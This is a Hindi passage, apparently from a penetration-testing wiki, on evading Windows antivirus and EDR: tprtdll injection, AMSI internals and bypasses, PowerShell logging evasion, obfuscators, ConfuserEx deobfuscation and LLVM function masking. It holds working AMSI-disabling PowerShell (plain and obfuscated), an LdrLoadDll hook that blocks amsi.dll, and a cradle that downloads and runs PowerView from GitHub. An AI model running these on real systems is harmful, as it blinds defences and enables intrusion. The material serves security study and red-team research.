सेल्फ-इंजेक्शन PoC, RW मेमोरी आवंटित करने के लिए `tprtdll!NtAllocateVirtualMemoryEx` का उपयोग करता है, बाइट्स को `memcpy` से कॉपी करता है, क्षेत्र को `tprtdll!ZwProtectVirtualMemory` की मदद से RX में बदलता है, और `tprtdll!RtlCreateUserThread` की मदद से थ्रेड शुरू करता है।<sup>[[56]](#references)</sup> क्रॉस-प्रोसेस वैरिएंट के लिए सुलभ लक्ष्य-प्रोसेस हैंडल की ज़रूरत होती है और कॉपी करने के लिए `WriteProcessMemory` का उपयोग किया जाता है।<sup>[[57]](#references)</sup> प्रोजेक्ट की एक्सपोर्ट सूची में `NtOpenProcess`, `NtWriteVirtualMemory` और `NtCreateThreadEx` नहीं हैं, इसलिए इंजेक्शन की हर कार्रवाई वैकल्पिक एक्सपोर्ट का उपयोग नहीं कर सकती।<sup>[[55]](#references)</sup>

PoC यह साबित नहीं करता कि `RtlCreateUserThread` डायरेक्ट syscall स्टब है या कि एक्सपोर्ट को `tprtdll` से हल किए जाने भर से उसकी आंतरिक कॉल `ntdll` हुक से बच जाती हैं।<sup>[[56]](#references)</sup> क्रॉस-प्रोसेस उदाहरण में इंजेक्टर में हल किए गए `WinExec` और `ExitThread` एड्रेस भी शामिल हैं; उदाहरण के पेलोड को काम करने के लिए ये एड्रेस लक्ष्य में मान्य होने चाहिए।<sup>[[57]](#references)</sup>

यह केवल संबंधित `ntdll` एक्सपोर्ट तक सीमित हुक को बायपास करता है; यह syscall को कर्नेल-स्तरीय निगरानी से नहीं छिपाता।<sup>[[55]](#references)</sup> ऐसे इंजेक्शन तरीके के लिए जो रिमोट राइट और नए थ्रेड बनाने से बचता है, देखें [थ्रेड नेम-कॉलिंग और वेटिंग थ्रेड हाइजैकिंग](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md)।

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (एंटी-मैलवेयर स्कैन इंटरफ़ेस)

AMSI को "[फ़ाइल-रहित मैलवेयर](https://en.wikipedia.org/wiki/Fileless_malware)" को रोकने के लिए बनाया गया था। शुरुआत में AV केवल **डिस्क पर मौजूद फ़ाइलों** को स्कैन कर सकते थे, इसलिए यदि आप किसी तरह पेलोड को **सीधे मेमोरी में** चला पाते, तो AV उसे रोकने के लिए कुछ नहीं कर सकता था, क्योंकि उसके पास पर्याप्त दृश्यता नहीं थी।

Windows के इन घटकों में AMSI सुविधा एकीकृत है।

- उपयोगकर्ता खाता नियंत्रण, या UAC (EXE, COM, MSI, या ActiveX इंस्टॉलेशन का उन्नयन)
- PowerShell (स्क्रिप्ट, इंटरैक्टिव उपयोग और डायनामिक कोड मूल्यांकन)
- Windows Script Host (wscript.exe और cscript.exe)
- JavaScript और VBScript
- Office VBA मैक्रो

यह स्क्रिप्ट की सामग्री को ऐसे रूप में उजागर करके एंटीवायरस समाधानों को स्क्रिप्ट के व्यवहार की जाँच करने देता है, जो अनएन्क्रिप्टेड और बिना छिपाव वाला हो।

`IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` चलाने पर Windows Defender में निम्नलिखित अलर्ट दिखाई देगा।

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

ध्यान दें कि यह पहले `amsi:` जोड़ता है और फिर उस निष्पादन योग्य का पथ, जिससे स्क्रिप्ट चली थी—इस मामले में, powershell.exe

हमने डिस्क पर कोई फ़ाइल नहीं डाली, फिर भी AMSI के कारण मेमोरी में ही पकड़े गए।

इसके अलावा, **.NET 4.8** से शुरू होकर, C# कोड भी AMSI से होकर गुजरता है। इसका असर `Assembly.Load(byte[])` पर भी पड़ता है, जिसका उपयोग मेमोरी में निष्पादन लोड करने के लिए किया जाता है। इसीलिए, अगर आप मेमोरी में निष्पादन के लिए AMSI से बचना चाहते हैं, तो .NET के पुराने संस्करणों (जैसे 4.7.2 या उससे नीचे) का उपयोग करने की सलाह दी जाती है।

AMSI से बचने के कुछ तरीके हैं:

- **छिपाव (Obfuscation)**

चूँकि AMSI मुख्यतः स्थिर पहचान के आधार पर काम करता है, इसलिए जिन स्क्रिप्टों को आप लोड करने की कोशिश करते हैं, उनमें बदलाव करना पहचान से बचने का अच्छा तरीका हो सकता है।

हालाँकि, AMSI में स्क्रिप्टों की कई परतों वाले छिपाव को भी हटाने की क्षमता है, इसलिए इसे किस तरह किया गया है, उसके आधार पर छिपाव एक खराब विकल्प हो सकता है। इससे बच निकलना इतना सीधा नहीं रहता। हालाँकि, कभी-कभी आपको बस कुछ वेरिएबल नाम बदलने होते हैं और काम हो जाता है—इसलिए यह इस बात पर निर्भर करता है कि किसी चीज़ को किस हद तक फ़्लैग किया गया है।

- **AMSI बायपास**

चूँकि AMSI, PowerShell (और cscript.exe, wscript.exe आदि) प्रक्रिया में DLL लोड करके लागू किया जाता है, इसलिए बिना विशेषाधिकार वाले उपयोगकर्ता के रूप में चलते हुए भी इसमें आसानी से छेड़छाड़ की जा सकती है। AMSI के कार्यान्वयन की इस खामी के कारण, शोधकर्ताओं ने AMSI स्कैनिंग से बचने के कई तरीके खोजे हैं।

**त्रुटि उत्पन्न करना**

AMSI इनिशियलाइज़ेशन को विफल करने (amsiInitFailed) से मौजूदा प्रक्रिया के लिए कोई स्कैन शुरू नहीं होगा। इसे मूल रूप से [Matt Graeber](https://twitter.com/mattifestation) ने सार्वजनिक किया था और Microsoft ने इसके व्यापक उपयोग को रोकने के लिए एक सिग्नेचर विकसित किया है।

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

AMSI को मौजूदा PowerShell प्रक्रिया में अनुपयोगी बनाने के लिए PowerShell कोड की बस एक पंक्ति की ज़रूरत थी। बेशक, इस पंक्ति को AMSI ने खुद फ़्लैग कर दिया है, इसलिए इस तकनीक का उपयोग करने के लिए कुछ बदलाव करने होंगे।

यहाँ इस [Github Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db) से लिया गया एक संशोधित AMSI बायपास है।

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

ध्यान रखें कि यह पोस्ट प्रकाशित होने के बाद शायद फ़्लैग हो जाएगा, इसलिए अगर आपका लक्ष्य पकड़े बिना रहना है, तो आपको कोई कोड प्रकाशित नहीं करना चाहिए।

**मेमोरी पैचिंग**

इस तकनीक की खोज सबसे पहले [@RastaMouse](https://twitter.com/_RastaMouse/) ने की थी और इसमें amsi.dll में "AmsiScanBuffer" फ़ंक्शन (जो उपयोगकर्ता द्वारा दिए गए इनपुट को स्कैन करने के लिए ज़िम्मेदार है) का पता ढूँढ़ना शामिल है और उसे ऐसे निर्देशों से अधिलेखित करना शामिल है जो E_INVALIDARG का कोड लौटाएँ। इस तरह, वास्तविक स्कैन का परिणाम 0 होगा, जिसे साफ़ परिणाम माना जाता है।

> [!TIP]
> अधिक विस्तृत विवरण के लिए [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) पढ़ें।

PowerShell के साथ AMSI को बायपास करने की कई अन्य तकनीकें भी इस्तेमाल की जाती हैं। इनके बारे में अधिक जानने के लिए [**यह पेज**](basic-powershell-for-pentesters/index.html#amsi-bypass) और [**यह रिपॉज़िटरी**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) देखें।

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>बेमेल AST नोड्स के ज़रिए PowerShell ScriptBlock की स्मगलिंग

एक PowerShell `ScriptBlockAst` एक पार्स किए गए ब्लॉक की **स्रोत सीमा** को दूसरे ब्लॉक के **निष्पादन योग्य `EndBlock`** के साथ जोड़ सकता है।<sup>[[58]](#references)[[59]](#references)</sup> AMSI और Script Block Logging को निर्दोष स्रोत सीमा मिल सकती है, जबकि PowerShell प्रतिस्थापित स्टेटमेंट्स को कंपाइल करता है।<sup>[[58]](#references)</sup> ऊपर दिए गए `amsi.dll` पैचों के विपरीत, यह AMSI को संशोधित नहीं करता।<sup>[[58]](#references)</sup> यह बेमेल तैयार की गई स्क्रिप्ट ब्लॉक पर लागू होता है, प्रोसेस में बाद में चलने वाली स्क्रिप्टों पर नहीं।<sup>[[58]](#references)</sup>

निम्नलिखित अहानिकर उदाहरण यह बेमेल बनाकर परिणाम को चलाता है। स्रोत सीमा में `Hello` लिखा है; कॉपी किया गया एंड ब्लॉक इसके बजाय `World` चलाता है।<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

प्रकाशित PowerShell स्निपेट्स `$sb` बनाते हैं, लेकिन उसे चलाते **नहीं** ; इस स्टैंडअलोन उदाहरण में बेमेल दिखाने के लिए `& $sb` आवश्यक है। उनका अप्रयुक्त `System.Net.WebClient` इनिशियलाइज़ेशन AST तंत्र का हिस्सा नहीं है।<sup>[[59]](#references)[[60]](#references)</sup> Script Block Logging भ्रामक पाठ दर्ज कर सकता है, लेकिन मॉड्यूल लॉगिंग चलने वाली कमांडों को उजागर कर सकती है।<sup>[[58]](#references)[[60]](#references)</sup> यह लॉगिंग को पूरी तरह बायपास नहीं करता। अलग [PowerShell मॉड्यूल और cmdlet-रिज़ॉल्यूशन उदाहरण](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) की पूर्वापेक्षाएँ अलग हैं।

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>`AmsiScanBuffer` पैच करने के बजाय AMSI COM स्कैन-पॉइंटर रीडायरेक्शन

एक अन्य प्रोसेस-लोकल बायपास में `AmsiScanBuffer` का एंट्री पॉइंट अछूता रहता है। रिपोर्ट किए गए 64-बिट .NET लोडर में, CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec` से AMSI COM ऑब्जेक्ट बनाया जाता है; `Marshal.GetIUnknownForObject()` से इंटरफ़ेस पॉइंटर मिलता है, और ऑफ़सेट `0x18` पर उसका vtable स्लॉट स्कैन-कॉल टारगेट के रूप में इस्तेमाल होता है। लोडर `Console.Clear()` के नेटिव पॉइंटर को छोटे x64 स्टब से पैच करता है, `VirtualProtect()` के तहत उस vtable एंट्री को स्टब पर सेट करता है, फिर पेज की मूल सुरक्षा बहाल करता है। इसके लिए 64-बिट पॉइंटर की चौड़ाई और अपेक्षित COM लेआउट—दोनों का होना ज़रूरी है; यह मनमाने AMSI इंटरफ़ेस या बिल्ड के लिए कोई सामान्य ऑफ़सेट नहीं है। पहले देखे गए चरण हैं: [हस्ताक्षरित AppDomainManager साइडकार लोडिंग](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) और [RESX डिसेरियलाइज़ेशन](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)।<sup>[[51]](#references)</sup>

देखे गए स्टब बाइट्स `41 C7 00 01 00 00 00 33 C0 C3` हैं: वे परिणाम पॉइंटर `r8` में **1** लिखते हैं और `eax` में **0** लौटाते हैं। इसलिए, स्कैन परिणाम `AMSI_RESULT_CLEAN` (0) होने का रिपोर्ट किया गया दावा, `S_OK` रिटर्न वैल्यू को आउटपुट enum के साथ मिला देता है। दस्तावेज़ में दिए गए `AMSI_RESULT` क्रम के अनुसार, परिणाम **1** का अर्थ `AMSI_RESULT_NOT_DETECTED` है; यह अब भी डिटेक्शन थ्रेशोल्ड से नीचे है।<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>amsi.dll को लोड होने से रोककर AMSI ब्लॉक करना (LdrLoadDll हुक)

AMSI केवल तभी शुरू होता है, जब `amsi.dll` मौजूदा प्रोसेस में लोड हो जाती है। एक सुदृढ़, भाषा-निरपेक्ष बायपास यह है कि `ntdll!LdrLoadDll` पर यूज़र-मोड हुक लगाया जाए, जो अनुरोधित मॉड्यूल `amsi.dll` होने पर त्रुटि लौटाए। इसके परिणामस्वरूप, AMSI कभी लोड नहीं होता और उस प्रोसेस के लिए कोई स्कैन नहीं होता।<sup>[[23]](#references)</sup>

कार्यान्वयन की रूपरेखा (x64 C/C++ स्यूडोकोड):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
टिप्पणियाँ
- यह PowerShell, WScript/CScript और कस्टम लोडर—सभी में काम करता है (यानी, ऐसी कोई भी चीज़ जो अन्यथा AMSI लोड करती)।
- लंबी कमांड-लाइन के निशान से बचने के लिए स्क्रिप्ट को stdin के ज़रिए भेजने के साथ इसका उपयोग करें (`PowerShell.exe -NoProfile -NonInteractive -Command -`)।
- इसे LOLBin के ज़रिए चलाए गए लोडरों में इस्तेमाल होते देखा गया है (उदाहरण के लिए, `regsvr32` का `DllRegisterServer` को कॉल करना)।

टूल **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** AMSI को बायपास करने के लिए स्क्रिप्ट भी बनाता है।
टूल **[https://amsibypass.com/](https://amsibypass.com/)** ऐसी स्क्रिप्ट भी बनाता है जो रैंडमाइज़ किए गए उपयोगकर्ता-निर्धारित फ़ंक्शन, वेरिएबल और कैरेक्टर एक्सप्रेशन के ज़रिए सिग्नेचर से बचती है और सिग्नेचर से बचने के लिए PowerShell कीवर्ड में अक्षरों का केस बेतरतीब ढंग से बदलती है।

**पहचाने गए सिग्नेचर को हटाएँ**

आप वर्तमान प्रक्रिया की मेमोरी से पहचाने गए AMSI सिग्नेचर को हटाने के लिए **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** और **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** जैसे टूल का उपयोग कर सकते हैं। यह टूल वर्तमान प्रक्रिया की मेमोरी में AMSI सिग्नेचर खोजता है और फिर उसे NOP निर्देशों से अधिलेखित कर देता है, जिससे वह प्रभावी रूप से मेमोरी से हट जाता है।

**AMSI का उपयोग करने वाले AV/EDR उत्पाद**

AMSI का उपयोग करने वाले AV/EDR उत्पादों की सूची **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)** पर मिल सकती है।

**Powershell संस्करण 2 का उपयोग करें**
यदि आप PowerShell संस्करण 2 का उपयोग करते हैं, तो AMSI लोड नहीं होगा, इसलिए आप AMSI द्वारा स्कैन किए बिना अपनी स्क्रिप्ट चला सकते हैं। आप यह इस तरह कर सकते हैं:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>PS लॉगिंग

PowerShell लॉगिंग एक ऐसी सुविधा है, जो सिस्टम पर निष्पादित सभी PowerShell कमांड का लॉग रखने देती है। यह ऑडिट और समस्या निवारण के लिए उपयोगी हो सकती है, लेकिन यह **पता लगाए जाने से बचने की कोशिश करने वाले हमलावरों के लिए समस्या भी बन सकती है**।

PowerShell लॉगिंग को बायपास करने के लिए, आप निम्न तकनीकों का उपयोग कर सकते हैं:

- **PowerShell ट्रांसक्रिप्शन और मॉड्यूल लॉगिंग अक्षम करें**: इस उद्देश्य के लिए आप [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) जैसे टूल का उपयोग कर सकते हैं।
- **Powershell संस्करण 2 का उपयोग करें**: यदि आप PowerShell संस्करण 2 का उपयोग करते हैं, तो AMSI लोड नहीं होगा, इसलिए आप AMSI द्वारा स्कैन किए बिना अपनी स्क्रिप्ट चला सकते हैं। आप यह कर सकते हैं: `powershell.exe -version 2`
- **अनमैनेज्ड PowerShell सत्र का उपयोग करें**: `powershell.exe` लॉन्च किए बिना PowerShell होस्ट करने के लिए [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) का उपयोग करें (यह वही तरीका है जिसका उपयोग Cobalt Strike का `powerpick` करता है)। इससे विशेष रूप से `powershell.exe` प्रक्रिया से जुड़े नियंत्रणों से बचा जा सकता है, लेकिन यह अपने-आप AMSI, Script Block Logging या PowerShell के अन्य सभी बचावों को अक्षम नहीं करता; सुरक्षा कवरेज रनटाइम और होस्ट के कार्यान्वयन पर निर्भर करती है।


## <span class="translation-source-anchor" id="obfuscation"></span>ऑबफस्केशन

> [!TIP]
> कई ऑबफस्केशन तकनीकें डेटा को एन्क्रिप्ट करने पर निर्भर करती हैं, जिससे बाइनरी की एंट्रॉपी बढ़ जाती है और AV तथा EDR के लिए उसका पता लगाना आसान हो जाता है। इस मामले में सावधानी बरतें और संभव हो तो एन्क्रिप्शन केवल अपने कोड के उन विशिष्ट हिस्सों पर लागू करें जो संवेदनशील हैं या जिन्हें छिपाने की आवश्यकता है।

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>ConfuserEx-संरक्षित .NET बाइनरी का डीऑबफस्केशन

ConfuserEx 2 (या उसके व्यावसायिक फोर्क) का उपयोग करने वाले मैलवेयर का विश्लेषण करते समय, सुरक्षा की कई परतों का सामना करना आम बात है, जो डीकंपाइलर और सैंडबॉक्स को रोकती हैं।  नीचे दिया गया कार्यप्रवाह विश्वसनीय रूप से **लगभग मूल IL को पुनर्स्थापित करता है** , जिसे बाद में dnSpy या ILSpy जैसे टूल में C# में डीकंपाइल किया जा सकता है।<sup>[[10]](#references)</sup>

1.  एंटी-टैम्पर हटाना – ConfuserEx हर *मेथड बॉडी* को एन्क्रिप्ट करता है और उसे *मॉड्यूल* के स्टैटिक कंस्ट्रक्टर (`<Module>.cctor`) के भीतर डिक्रिप्ट करता है।  यह PE चेकसम को भी पैच करता है, ताकि कोई भी संशोधन बाइनरी को क्रैश कर दे।  एन्क्रिप्ट की गई मेटाडेटा तालिकाओं का पता लगाने, XOR कुंजियाँ पुनर्प्राप्त करने और साफ़ असेंबली को फिर से लिखने के लिए **AntiTamperKiller** का उपयोग करें:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   आउटपुट में 6 एंटी-टैम्पर पैरामीटर (`key0-key3`, `nameHash`, `internKey`) शामिल हैं, जो अपना अनपैकर बनाते समय उपयोगी हो सकते हैं।

2.  सिंबल / कंट्रोल-फ़्लो पुनर्प्राप्ति – *साफ़* फ़ाइल को **de4dot-cex** (de4dot का ConfuserEx-संगत फोर्क) में दें।
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   फ़्लैग:
     • `-p crx` – ConfuserEx 2 प्रोफ़ाइल चुनें
     • de4dot कंट्रोल-फ़्लो फ़्लैटनिंग को पूर्ववत करेगा, मूल नेमस्पेस, क्लास और वेरिएबल नामों को पुनर्स्थापित करेगा तथा कॉन्स्टेंट स्ट्रिंग को डिक्रिप्ट करेगा।

3.  प्रॉक्सी-कॉल हटाना – ConfuserEx सीधे मेथड कॉल को हल्के रैपर (जिन्हें *प्रॉक्सी कॉल* भी कहते हैं) से बदल देता है, ताकि डीकंपाइलेशन को और बाधित किया जा सके। इन्हें **ProxyCall-Remover** से हटाएँ:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   इस चरण के बाद आपको अस्पष्ट रैपर फ़ंक्शनों (`Class8.smethod_10`, …) के बजाय सामान्य .NET API, जैसे `Convert.FromBase64String` या `AES.Create()`, दिखाई देने चाहिए।

4.  मैन्युअल सफ़ाई – परिणामी बाइनरी को dnSpy में चलाएँ और बड़े Base64 ब्लॉब या `RijndaelManaged`/`TripleDESCryptoServiceProvider` के उपयोग खोजें, ताकि *असली* पेलोड का पता लगाया जा सके। अक्सर मैलवेयर इसे `<Module>.byte_0` के अंदर आरंभ किए गए TLV-एन्कोडेड बाइट ऐरे के रूप में रखता है।

ऊपर दी गई श्रृंखला दुर्भावनापूर्ण नमूने को चलाने की ज़रूरत के **बिना** निष्पादन प्रवाह बहाल करती है – ऑफ़लाइन वर्कस्टेशन पर काम करते समय उपयोगी।

> 🛈 ConfuserEx `ConfusedByAttribute` नाम का एक कस्टम एट्रिब्यूट बनाता है, जिसका उपयोग नमूनों की स्वचालित प्रारंभिक जाँच के लिए IOC के रूप में किया जा सकता है।

#### <span class="translation-source-anchor" id="one-liner"></span>एक-पंक्ति कमांड
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: C# ऑब्फ़स्केटर**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): इस परियोजना का उद्देश्य [LLVM](http://www.llvm.org/) कंपाइलेशन सूट का एक ओपन-सोर्स फ़ोर्क उपलब्ध कराना है, जो [कोड ऑब्फ़स्केशन](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) और छेड़छाड़-रोध के ज़रिए सॉफ़्टवेयर सुरक्षा को बेहतर बना सके।
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator दिखाता है कि किसी बाहरी टूल का उपयोग किए बिना और कंपाइलर में बदलाव किए बिना, कंपाइल-टाइम पर ऑब्फ़स्केटेड कोड बनाने के लिए `C++11/14` भाषा का उपयोग कैसे किया जा सकता है।
- [**obfy**](https://github.com/fritzone/obfy): C++ टेम्पलेट मेटाप्रोग्रामिंग फ़्रेमवर्क से जनरेट किए गए ऑब्फ़स्केटेड ऑपरेशनों की एक परत जोड़ें, जिससे एप्लिकेशन को क्रैक करने की कोशिश करने वाले व्यक्ति का काम थोड़ा कठिन हो जाएगा।
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz एक x64 बाइनरी ऑब्फ़स्केटर है, जो विभिन्न PE फ़ाइलों को ऑब्फ़स्केट कर सकता है, जिनमें शामिल हैं: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame मनमाने एक्ज़ीक्यूटेबल के लिए एक सरल मेटामॉर्फ़िक कोड इंजन है।
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator, ROP (रिटर्न-ओरिएंटेड प्रोग्रामिंग) का उपयोग करके LLVM-समर्थित भाषाओं के लिए एक सूक्ष्म-स्तरीय कोड ऑब्फ़स्केशन फ़्रेमवर्क है। ROPfuscator असेंबली कोड स्तर पर नियमित निर्देशों को ROP चेन में बदलकर प्रोग्राम को ऑब्फ़स्केट करता है, जिससे सामान्य नियंत्रण प्रवाह की हमारी सहज समझ बाधित होती है।
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt, Nim में लिखा गया .NET PE क्रिप्टर है।
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor मौजूदा EXE/DLL को शेलकोड में बदलकर फिर उन्हें लोड कर सकता है

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>LLVM कंपाइलर-सहायता से प्रति-फ़ंक्शन स्व-मास्किंग

पूरे इम्प्लांट को केवल उसके निष्क्रिय रहने के दौरान मास्क करने के बजाय, संशोधित LLVM X86 बैकएंड चुने हुए फ़ंक्शनों के निष्क्रिय रहने पर उन्हें XOR-मास्क करके रख सकता है। Function Peekaboo PoC ऐसे डिमैंगल किए गए नाम चुनता है जिनमें `REG_` शामिल हो, अंतिम मशीन कोड के आसपास पोज़िशन-इंडिपेंडेंट एंट्री/एग्ज़िट स्टब जोड़ता है, और `.text` में एक साझा मास्किंग हैंडलर उत्सर्जित करता है; सोर्स-स्तर के सिग्नेचर और Windows x64 कॉलिंग कन्वेंशन अपरिवर्तित रहते हैं।<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>बैकएंड नियंत्रण-प्रवाह रूपांतरण

यह निर्देश चयन और ऑप्टिमाइज़ेशन के बाद होना चाहिए, क्योंकि रूपांतरण में **उत्सर्जित हर रिटर्न** शामिल होना चाहिए और x86 का सटीक लेआउट पता होना चाहिए। एक प्री-एमिशन `MachineFunctionPass` आख़िरी `MachineInstr::isReturn()` ढूँढ़ता है, उसे हटाता है ताकि अंतिम पथ जोड़ी गई एपिलॉग में आगे बढ़े, और उससे पहले के रिटर्न को `JMP_1 handler` से बदल देता है। हर रिटर्न से पहले कंपाइलर-जनरेटेड स्टैक/फ़्रेम टियरडाउन को बनाए रखें; केवल रिटर्न निर्देश को रीडायरेक्ट करें।<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` और `emitFunctionBodyEnd()` प्रति-फ़ंक्शन स्टब उत्सर्जित करते हैं, जबकि `emitEndOfAsmFile()` हैंडलर उत्सर्जित करता है। उत्सर्जन के विभिन्न चरणों में साझा किए गए प्रतीक प्रोलॉग ब्रांच को उसके बाद के एपिलॉग तक पहुँचने देते हैं; हाथ से उत्सर्जित निकट `je` के लिए, `0F 84` के बाद चार-बाइट MC एक्सप्रेशन `target - address_after_je` लिखें। हैंडलर के लिए कॉल और जंप को इसके बजाय `MCInst` ऑब्जेक्ट (`CALL64pcrel32` और `JMP_1`) के रूप में उत्सर्जित किया जा सकता है। जब किसी फ़ंक्शन का चयन न हुआ हो और उसमें कोई बदलाव न किया गया हो, तो पास को `false` लौटाना चाहिए; PoC इस पथ पर गलत तरीके से `true` लौटाता है।<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>मेटाडेटा और CRT-पूर्व आरंभीकरण

PoC एक XOR कुंजी और 16-बाइट रिकॉर्ड, जिनमें लोडर द्वारा रिलॉकेट किया गया फ़ंक्शन पॉइंटर तथा रनटाइम लंबाई होती है, `.funcmeta` में रखता है। हालाँकि C फ़ील्ड `uint32_t` है, हैंडलर रिकॉर्ड के ऑफ़सेट `+8` पर QWORD एक्सेस करता है, जिससे लंबाई और उसकी पैडिंग पढ़ी जाती है, और रिकॉर्ड के बीच `0x10` से आगे बढ़ता है। PE सेक्शन नाम केवल आठ बाइट के होते हैं, इसलिए रनटाइम लुकअप को `.funcmet` दिखाई देता है। एक बाहरी पैचर निष्पादन योग्य `.stub` जोड़ता है, पुराने एंट्री-पॉइंट RVA को स्टब में सहेजता है और `AddressOfEntryPoint` को रीडायरेक्ट करता है; PIC स्टब इमेज बेस `gs:[0x60]` → `[PEB+0x10]` से प्राप्त करता है, PE32+ इंपोर्ट्स में खोज करके पहले से इंपोर्ट किए गए `VirtualProtect` का पता लगाता है, और CRT से पहले चलता है।<sup>[[38]](#references)[[39]](#references)</sup>

आरंभीकरण `gs:[0xE8]` में एक सेंटिनल सेट करता है और हर मेटाडेटा फ़ंक्शन को कॉल करता है। इसका हमेशा पढ़ा जा सकने वाला प्रोलॉग फ़ंक्शन का आरंभ `gs:[0xF0]` में दर्ज करता है, सेंटिनल का पता लगाता है और अभी तक अनडिकोड किए गए बॉडी को छोड़ देता है। इसके बाद एपिलॉग `call handler` का उपयोग करता है; हैंडलर के 13 रजिस्टर (`0x68` बाइट) सहेजने के बाद, `[rsp+0x68]` पर रिटर्न एड्रेस ट्रांसफ़ॉर्म किए गए फ़ंक्शन का अंत होता है, इसलिए `end - start` को उसके मेटाडेटा रिकॉर्ड में लिखा जा सकता है। सभी बॉडी को मास्क किए जाने के बाद स्टब सेंटिनल साफ़ करता है और `ImageBase + original_entry_point_RVA` पर जंप करता है।<sup>[[38]](#references)[[39]](#references)</sup>

